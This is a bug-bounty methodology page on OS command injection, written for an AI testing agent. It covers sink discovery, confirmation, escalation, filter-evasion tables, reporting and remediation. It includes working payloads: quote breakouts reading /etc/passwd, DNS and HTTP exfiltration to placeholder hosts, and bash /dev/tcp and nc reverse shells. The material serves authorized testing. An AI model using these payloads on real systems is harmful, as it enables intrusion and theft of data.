---
class: command-injection
kind: bug-bounty-methodology
audience: ai-agent
version: 1.0
last-refresh: "2026-11-28"
source: "authored to vault conventions; structure and triage model from external review (Microsoft Copilot, GPT-6.2 Sol, 2026-11-28); operational sections operator-authored after the model declined payload content; all factual claims dual-verified"
provenance: "upstream facts: POSIX.1-2024 Shell Command Language §2.2.2/§2.2.3/§2.2.4/§2.6/§2.9 (pubs.opengroup.org, accessed 2026-11-28), GNU Bash manual (ANSI-C quoting, restricted mode, /dev/tcp redirections), Microsoft cmd/PowerShell documentation, RFC 1035 §2.3.4/§3.1, PortSwigger Web Security Academy (OS command injection labs), commix upstream documentation; corpus: 157 writeup files (marker-gated; internal coverage ledger); fact-check trail: reviewer verdict table (GPT-6.2 Sol, web-searched) + agent-side primary-source verification — corrections applied: IFS field-splitting semantics, POSIX.1-2024 dollar-single-quote standardization, brace expansion portability, glob resolution non-guarantee, DNS 63-octet label limit, batch percent-doubling scope"
---

# Command Injection Methodology

Companion overview: [[command-injection]]. Tools are named in prose; the
tools vault owns their reference pages. Ecosystem-specific details
(language-by-language process APIs, gadget chains) live in the
technology vault units — this page owns the class-generic operator path.

## 1. The command-injection model in one page

The task: determine whether caller-controlled data changed the meaning
of the command, or whether the intended program simply acted on the
data. Represent the chain as separate facts:

```
origin → transforms → final consumer → controlled grammar
       → effective identity → observed result
```

A filename can be an ordinary operand at the launcher, an option at the
utility, and source text at a later wrapper. Classify each transition
separately; the first demonstrated unintended interpretation is the
root cause, later interpreters and effects are consequences.

### Where the money is (triage priority)

| Evidence pattern | What it establishes | What it does not establish |
|---|---|---|
| Interactive execution tied to the originating request and process | Strong execution claim if attributable and context-documented | Root, host access, or access outside the worker's boundary |
| Blind execution with correlated runtime evidence | A command path confirmed without an HTTP output channel, when independent evidence attributes execution to the vulnerable path | Arbitrary command selection merely because a callback or latency difference occurred |
| Second-order source-to-sink path | The write and the trigger are separately reportable prerequisites | Production exploitability if the deployed trigger, consumer, or permissions are unverified |
| Argument injection only | Caller changes options/arguments of a fixed utility; strong if the induced behavior has material consequence | Shell execution merely because the utility behaves differently |
| Parser error, reflection, delay, or callback alone | An observation to reconcile with implementation or telemetry | The identity of the parser, or an execution claim on its own |

### Triage intake

- Caller: which endpoint, field, role, tenant, object? Can the caller
  write the value AND trigger its consumption?
- Sink: which API and which exact wrapper consume the value? Is the
  executable fixed? Are options fixed? Is any string interpreted as
  source?
- Platform: which OS, actual interpreter, executable type, deployed
  version? Mark missing deployment facts [VERIFY].
- Transformations: which decoding and validation occur at ingress,
  storage, dequeue, and process launch?
- Observability: stdout, stderr, exit status, runtime events, worker
  logs, file events, egress events — which belong to the same causal
  chain?
- Proof level: what was observed at runtime, what is proved by code,
  what remains inference?
- Identity: which service account or workload identity is effective at
  the final sink, not just at the HTTP layer?

Confidence labels: `confirmed-runtime` (correlated evidence shows the
behavior in the named runtime), `confirmed-in-code` (inspected source
establishes the path; deployment effect not implied), `suspected`
(signal consistent, alternative explanations open), `not-observed`
(channel produced nothing under recorded conditions — not a class-wide
negative), `not-applicable` (the design shows the parser never receives
the value on that path).

## Phase 0: Find the sink

Field names are reading cues, not findings. `command` may be a safe
enum; `title` may end up in generated source. Prefer route definitions,
schemas, task registrations, and worker entry points over name-based
guesses.

| Vocabulary | How to read it |
|---|---|
| cmd, exec, run, command, task, job | Distinguish a task ID in a fixed registry from text forwarded to a runner |
| host, ip, ping, target | Typed network operation, fixed utility, or command wrapper? |
| file, dir, path, format | Separate object authorization, path resolution, option parsing, and shell parsing |
| convert, compress, resize, process, print, export | Locate the worker or adapter that invokes the utility |
| debug, test, do, action, option | Fixed action mapping or caller-controlled semantics passed across? |

Feature families that shell out (follow the feature, not the endpoint):
connectivity and health (ping/DNS/WHOIS — native or external utility?),
file processing (original metadata and server-generated names travel
separately into converters and thumbnailers), print/export (template
rendering vs command construction vs renderer options), archive/backup
(file selection, archive naming, job scheduling, execution), scheduled
tasks (read the final job representation — a structured API request can
feed a source-generating scheduler adapter), mail piping (the handler
consuming the message, not the mailbox ingress), DevOps tooling (the
point where a controller hands data to a runner under a different
identity).

Record how the final value is built: concatenation/interpolation
(capture the assignment and the consumer), template or generated script
(capture the template, the inserted field, and the interpreter of the
rendered artifact), environment or configuration (the variable write
and the later read — value use vs source evaluation), argument sequence
(executable identity, argument positions, later wrapper or option
parsing), queue or scheduler (writer, object identifier, consumer,
scheduler configuration, trigger).

Identify the parser from the deployed path — launcher configuration,
script metadata, process ancestry, worker configuration are primary
evidence; error strings are supporting evidence only. On Unix-like
deployments, record what actually implements `sh` — do not assume bash
when only a shell name is visible. On Windows, distinguish cmd.exe,
PowerShell, batch files, and native executables: PowerShell parses its
source and then performs a separate native argument-passing step.

## Phase 1: Confirm (operator kit)

A confirmation should survive a reviewer asking "what else could have
produced that observation?"

### The metacharacter ladder (POSIX sh family)

| Metachar | Meaning | Unquoted sink | Single-quoted sink | Double-quoted sink |
|---|---|---|---|---|
| `;` | command separator | yes | breakout needed | breakout needed |
| `&` | async separator | yes | breakout needed | breakout needed |
| `&&` / `\|\|` | conditional list | yes | breakout needed | breakout needed |
| newline | command separator | yes, if newlines survive transport | breakout needed | breakout needed |
| `` `cmd` `` | backquote substitution (legacy) | yes | no | yes |
| `$(cmd)` | command substitution | yes | no | yes |

POSIX rules the ladder rides on: `$()` and backquotes keep their
substitution meaning inside double quotes (the quotes prevent field
splitting of the result, not the substitution itself). Single quotes
preserve the literal value of everything inside; a backslash cannot
escape the closing single quote — escaping a single-quoted context
requires an unescaped `'` in your input.

### Quoting breakout patterns (when the sink wraps your input)

- Sink builds `'INPUT'`: `x'; cat /etc/passwd; echo '` — the trailing
  `echo '` re-closes the dangling quote so the total string parses.
- Sink builds `"INPUT"`: `"; cat /etc/passwd; echo "` — or stay inside
  the quotes: `$(cat /etc/passwd)` executes because double quotes do not
  suppress command substitution.
- Sink builds `INPUT` unquoted: the full ladder works directly.

Windows differences: cmd.exe separators are `&`, `&&`, `||`; newline
separates commands in batch files but not within a single `cmd /c`
string; `%VAR%` expands at parse time. PowerShell: `;` separates
statements, `$()` executes inside double-quoted strings, backtick is the
escape character, single-quoted strings are literal (breakout mirrors
the POSIX single-quote pattern).

### Canary payloads (proof per channel, in decision order)

1. **Inline echo**: `; echo 7f3k9d` (Windows: `& echo 7f3k9d`).
   Canary string in the response body = the shell ran AND stdout
   returns. Strongest channel; stop here if it works.
2. **Error channel**: `; cat /nonexistent-7f3k9d`. Shell or file error
   text (distinct from the application's error format) in the response
   = the shell's stderr crosses back. Distinguish which layer produced
   the error before claiming the shell.
3. **Timing**: `; sleep 10` (Linux); `& ping -n 10 127.0.0.1`
   (Windows — `sleep.exe` is not shipped with Windows by default;
   Resource Kit legacy, and `timeout` needs console input). Compare
   against a baseline repeat; account for queue and worker latency
   before trusting the delta.
4. **OAST (blind)**: `; nslookup $(whoami).7f3k9d.oast.example.com`
   (Linux) / `& nslookup %USERNAME%.7f3k9d.oast.example.com` (cmd).
   Interaction plus the data label in the DNS query = the command ran
   and data crossed. `curl http://198.51.100.10/$(id)` where HTTP
   egress is allowed. Note: the expansion is done by the invoking
   shell, not by nslookup/curl — the payload shape assumes shell
   expansion, and the expanded result must stay a valid DNS label.
5. **Filesystem side-effect (no egress)**: `; touch /tmp/7f3k9d`, then
   read it back through any file-read primitive (LFI, path traversal,
   error-based read) — second-order confirmation.

Channel-interpretation discipline (what each result actually proves):
an inline match can be reflection or cached output; an error can come
from the utility, the application, or a gateway; a delay can be DNS
latency, a slow legitimate utility, rate limiting, or worker contention
— baseline it; a callback can come from an intended resolver, URL
preview, or security tooling — correlate with the request, worker, and
process. Absent stdout does not negate trustworthy execution telemetry,
and a callback alone does not establish which component caused it.

Keep control and interpretation separate in the record: the exact field
originated in a caller-controlled context (control); the value reached
the builder after decoding/normalization (propagation); the consumer
treated it as source, option, or operand (interpretation); the observed
behavior (effect); the binding to the same request/object/worker/process
where identifiers exist (attribution). For second-order paths, keep a
write ID and a trigger ID; if the job consumes a refreshed object,
preserve the consumed version too.

### Blind confirmation decision tree

1. Any observable output channel? → inline/error canaries.
2. No output, but egress possible? → OAST canary with a data label
   (whoami/hostname as subdomain).
3. No egress? → timing oracle (validate with baseline repeats; beware
   scheduler latency and upstream timeouts masking worker duration).
4. Nothing observable at all? → filesystem marker plus a separate read
   primitive, or treat as unconfirmed and move to source review
   (`confirmed-in-code` at best).

## Phase 2: Escalate (what the position buys)

Identity ceiling first: `; id` / `; whoami; groups` (Windows:
`& whoami /all`). The exec identity bounds every later claim — file
permissions, mount boundaries, workload credentials, sandbox policy,
and network policy can reduce or expand what the execution is worth.

**Read primitives.** Inline: `; cat /etc/passwd`, `; cat /path 2>&1`
(error channel carries the content when the path is wrong). Blind read
via the filesystem-marker + read-back pattern from Phase 1.

**Write + webroot drop.** `; id > /var/www/html/.well-known/7f3k9d.txt`
then HTTP-fetch it — any path the web server serves turns command
output into an inline-readable channel. Webroot location is
per-target [VERIFY]; the pattern generalizes to any served or
readable-by-another-principal path.

**Blind exfil via DNS.** `; nslookup $(cat /path/to/target | head -c
24 | xxd -p | tr -d '\n').7f3k9d.oast.example.com` — hex-encode the
chunk into subdomain labels. DNS labels are limited to 63 octets and
the full name to 255 octets on the wire (RFC 1035 §2.3.4): chunk to
~30 hex characters per label, use multiple labels or multiple queries
for more. Per-character extraction when every byte counts.

**Interaction (report-grade one-liners, scope-crossing — authorized
programs only, stop at proof).**

- `bash -i >& /dev/tcp/198.51.100.10/4444 0>&1` — bash-specific:
  the `/dev/tcp/host/port` redirection is a bash feature (documented in
  the GNU Bash manual), absent from dash and POSIX; the `>&` token dies
  to some filters.
- `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 198.51.100.10
  4444 >/tmp/f` — needs `nc` on target; busybox images may lack it
  [VERIFY].
- Windows generally needs a dropped binary or PowerShell one-liners;
  the latter depend on execution policy and AMSI state [VERIFY per
  target].

**Second weakness.** The shell boundary failing in a report worker is
the root cause of execution; a separate overbroad mount or credential
exposure is why the blast radius is larger. Report them as two findings
when both are evidenced. Enumerate the identity's read/write reach
before writing impact: filesystem policy, mounted resource inventory,
secret-mount configuration, token scope, network policy, egress
telemetry. Egress is not itself SSRF — the SSRF class applies to an
independently established fetch boundary; refer to the LFI/path
traversal unit when a separate file-selection boundary is involved.

## Phase 3: Bypass classes (filter evasion table)

A blacklist, a WAF block, and a missing observable are not equivalent
to a safe sink. The durable question is whether untrusted values can
reach an interpreter as source after every transformation.

| Filter family | Transformation | Example (placeholders) | Platform notes |
|---|---|---|---|
| space blacklist | `${IFS}` | `cat${IFS}/etc/passwd` | POSIX; IFS governs field splitting of unquoted expansion results — default value is space, tab, newline, so the unquoted `${IFS}` expansion splits into a separator |
| space blacklist | `<` input redirect | `cat</etc/passwd` | POSIX |
| space blacklist | brace expansion | `{cat,/etc/passwd}` | bash and ksh93 only; dash does not support it, POSIX.1-2024 leaves it implementation-defined — not portable sh |
| keyword blacklist | quote-split | `c'a't /etc/passwd`, `ca"t"` | POSIX: adjacent quoted and unquoted segments form one word; quote removal strips the delimiters wherever they appear in the word |
| keyword blacklist | backslash-split | `ca\t /etc/passwd` | POSIX sh |
| keyword blacklist | variable concat | `a=c;b=at;$a$b /etc/passwd` | POSIX |
| keyword blacklist | hex escapes | `$'\x63\x61\x74' /etc/passwd` | historically a bash/ksh extension; standardized in POSIX.1-2024 §2.2.4 — current upstream dash implements it, older releases do not; portability depends on the deployed shell |
| keyword blacklist | base64 pipe | `echo Y2F0IC9ldGMvcGFzc3dk|base64 -d|sh` | needs a resolvable `base64` command on the target (binary, function, or builtin) |
| path blacklist | glob | `/???/c?t /???/p?ss??` → `cat /etc/passwd` | glob characters `?` `*` survive most blacklists; matches are filesystem-dependent — not guaranteed to resolve to the intended executable, test on the actual image |
| cmd.exe keyword | caret-split | `w^h^o^a^m^i` | `^` is cmd's escape char; carets are consumed at parse time — one per parsing pass, so two layers need `^^` |
| cmd.exe keyword | case-insensitive variable | `%CoMsPeC%` | cmd environment variable names are case-insensitive; `%ComSpec%` resolves the interpreter path regardless of a `cmd` keyword filter |
| PowerShell keyword | backtick-split | `I`EX`, `Who``ami` | backtick is the PowerShell escape character |
| WAF (layer 7) | encoding families | URL-encode `%3B`, hex, double-encode `%%3B` when a decode hop exists, unicode homoglyphs when a normalizing layer precedes the parser | depends on the number and order of decode layers [VERIFY per target] |

Order of attack: encoding → split/concat → glob → base64 → timing-only
blind. Each failed family narrows the filter's implementation; record
which families died — that map IS the filter signature, and it tells
you which primitives survive for escalation.

**Platform quirks that silently kill bypasses.** dash/POSIX sh: no
brace expansion, and `$'...'` only on current releases — bash-isms die.
BusyBox: coreutils may be applets; `base64`, `nc` availability
[VERIFY]. Restricted bash (rbash): prohibits `cd`, command names
containing `/` (absolute and relative paths), and output redirections —
GNU Bash restricted mode; test which restrictions the deployment
actually applies. cmd.exe: `^` consumed once per parsing pass; `%%`
only for FOR-loop metavariables in batch files (environment variables
keep single `%`). PowerShell 7.3+: `$PSNativeCommandArgumentPassing`
(Legacy/Standard/Windows; default Windows-on-Windows, Standard
elsewhere) changes how native-executable arguments are quoted —
preservation of embedded quotes and empty arguments differs by mode
[VERIFY installed version].

## Phase 4: Report

Write the impact as a chain:

```
caller prerequisites → violated boundary → demonstrated consequence
                     → unverified dependencies
```

Example narrative: an authenticated user with report-edit permission
can save an export label that reaches the export worker without the
field being preserved as data; the worker embeds the label into command
source and passes that source to its interpreter; the code review
establishes the boundary violation; the production worker's effective
identity, mounted resources, and egress were not verified, so broader
access is not claimed. Where runtime telemetry exists, replace the
third sentence with the exact observed effect and its evidence
reference. For a delayed job, name who can save the value, who can
trigger the job, and whether the trigger runs automatically.

Severity anchors:

| Anchor | What materially changes severity |
|---|---|
| Remote caller can control command source | Authentication, required privileges, user interaction, trigger reliability, execution scope matter more than whether an interactive session exists |
| Blind execution independently attributed | Lack of an HTTP response channel does not itself reduce impact; weak attribution reduces confidence |
| Low-privilege write, higher-privilege execution | Separate the identities; an automatic trigger plus a privileged worker makes the chain materially stronger |
| Fixed-utility argument injection | Rate the behavior the options actually enable; do not claim generic RCE, do not dismiss material effects |
| Suspected parser control only | Report as unconfirmed or source-review finding with the deployment limitation stated |

Do not make an interactive shell the standard for a valid finding —
stop when the claim is supported. Do not count the same underlying
behavior as multiple findings without evidence of independent root
causes.

### Remediation

**Design A: remove the shell.** Prefer a language-native API (e.g.
Python's `gzip`/`shutil` instead of shelling out to gzip); when an
external utility is necessary, select the executable in trusted code,
use structured argument arrays, map public choices to application-owned
options, check the utility's option/operand contract, and preserve that
boundary through every wrapper.

```python
# Before (schematic): request-derived filename formatted into command
# text and passed to subprocess.run(..., shell=True).
# After: caller selects an authorized object at a separate layer; this
# function receives its bytes through already-opened streams.
import gzip, shutil
from typing import BinaryIO

def write_gzip(source: BinaryIO, destination: BinaryIO) -> None:
    with gzip.GzipFile(filename="", mode="wb", fileobj=destination,
                       mtime=0) as compressed:
        shutil.copyfileobj(source, compressed)
```

Regression: round-trip the compression (`gzip.decompress` of the output
equals the input); separately assert denial of unauthorized object
access and absence of any process launch.

**Design B: shell only for fixed, trusted source.** If a legacy
operation genuinely needs shell features, keep shell source in a
reviewed fixed script (or a small allowlist of fixed scripts), map task
IDs to those scripts in application code, pass values as data through
an explicit typed contract, validate the requested operation and each
argument, and never join those values back into source inside the
script. Keep stdout/stderr/exit status distinct; return a bounded
application result rather than raw interpreter output. Compact the
worker's privileges and ambient environment as defense in depth, not as
a substitute for the parser fix.

Fix acceptance criteria: the patched path no longer embeds caller data
in command source; only server-owned task mappings select executables;
invalid options, unknown operations, and unauthorized objects fail
before launch; queued jobs and alternate entry points enforce the same
contract; supported filenames and ordinary operations still work; the
worker's effective identity and expected output channels are documented;
if the report was based on a deployed path, patch verification covers
that worker and wrapper, not only the request handler.

## Appendix: tool mapping in prose

**commix** automates detection and exploitation of command and code
injection: results-based and blind techniques (boolean-, time-, and
file-based observations), out-of-band and shell capabilities, and
tamper scripts that transform test input for filter/WAF evasion. When
reviewing commix evidence, record the exact revision, technique, and
artifacts; an automated classification does not establish effective
identity or business impact. **Burp Repeater** edits and resends
individual messages — keep a readable record of benign controls;
**Burp Intruder** automates request variations at defined positions
(bounded, schema-derived sets for validation). **interactsh** and Burp
**Collaborator** record out-of-band interactions — retain the
correlation identifier, timestamp, protocol, and alternative causes,
and attribute the originating process before treating an interaction as
evidence of command execution. Generic parameter wordlists are
vocabulary aids, not proof that a feature accepts a field or invokes a
process.

## Silent failure modes

| What goes quiet | Why the conclusion can be wrong | What to inspect instead |
|---|---|---|
| Wrong interpreter | The assumed shell never sees the value, or a nested wrapper interprets it later | Process ancestry, launcher configuration, the final wrapper |
| Wrong quote context | A value displayed in a log is not the text the parser received | The builder, serialized arguments, the parser boundary in a recording test |
| Wrong platform | HTTP server, queue worker, and developer environment can differ | The deployment specification of the worker that owns the sink |
| Different decoding | The gateway and worker may see different representations of the same field | Canonical values before validation and at consumption |
| Minimal image / missing utility | A process can start while the expected utility or applet is absent | Image manifest, executable inventory, exit status [VERIFY] |
| Restricted shell | Restrictions affect particular operations without disabling the interpreter; command substitution may still work | Actual interpreter profile, runtime policy [VERIFY] |
| Windows parser mismatch | cmd.exe, PowerShell, and the native executable each apply their own parsing rules | The full launcher chain, executable type, argument-passing mode |
| No inline output | The worker captures, discards, or logs output separately from the request | Worker logging, stream handling, job correlation |
| No callback | Tool availability, DNS policy, a proxy, or egress rules may account for the absence | Existing process, resolver, and egress telemetry |
| No measurable delay | The HTTP request finishes before the worker starts, or an upstream timeout masks the worker's duration | Separate request, queue, and execution timestamps |
| Expected child process observed | A legitimate converter or diagnostic utility starting is not proof the caller changed the command | Compare the normal process contract with what the evidence says the caller controls |

## References (v1.0 verification trail)

- POSIX.1-2024 Shell Command Language, §2.2.2 (single quotes), §2.2.3
  (double quotes), §2.2.4 (dollar-single-quotes, `\x` escapes), §2.5.3
  (IFS), §2.6.5 (field splitting), §2.6.6 (pathname expansion), §2.9.3
  (list separators) — pubs.opengroup.org, accessed 2026-11-28.
- GNU Bash Reference Manual: ANSI-C quoting, restricted mode,
  redirections (`/dev/tcp/host/port`), brace expansion — accessed
  2026-11-28.
- Microsoft documentation: cmd.exe (escape character, `&`/`&&`/`||`,
  percent rules in batch FOR metavariables), PowerShell (about_Parsing,
  about_Quoting_Rules, PSNativeCommandArgumentPassing in 7.3+),
  ping/nsllookup references — accessed 2026-11-28.
- RFC 1035 §2.3.4 (63-octet labels), §3.1 (255-octet wire name) —
  accessed 2026-11-28.
- PortSwigger Web Security Academy, OS command injection labs
  (blind time-delay canaries) — accessed 2026-11-28.
- commix upstream documentation (detection modes, tamper scripts) —
  accessed 2026-11-28.
- Reviewer fact-check: 17-claim verdict table (GPT-6.2 Sol with web
  search, 2026-11-28) — 6 CONFIRMED, 10 CORRECTED (all corrections
  applied above), 1 NOT VERIFIED (timing-canary phrasing resolved via
  PortSwigger + Resource Kit history).
